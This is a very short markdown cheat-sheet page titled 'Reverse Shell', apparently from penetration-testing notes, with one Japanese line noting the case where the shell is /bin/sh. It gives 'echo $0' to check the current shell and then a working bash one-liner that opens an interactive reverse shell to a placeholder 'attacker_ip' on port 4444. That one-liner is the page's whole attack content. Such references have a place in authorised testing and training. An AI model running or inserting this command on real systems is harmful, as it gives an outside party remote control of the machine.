---
title: Reverse Shell
---

```sh
echo $0
```

shellが/bin/shの場合

```sh
bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'
```

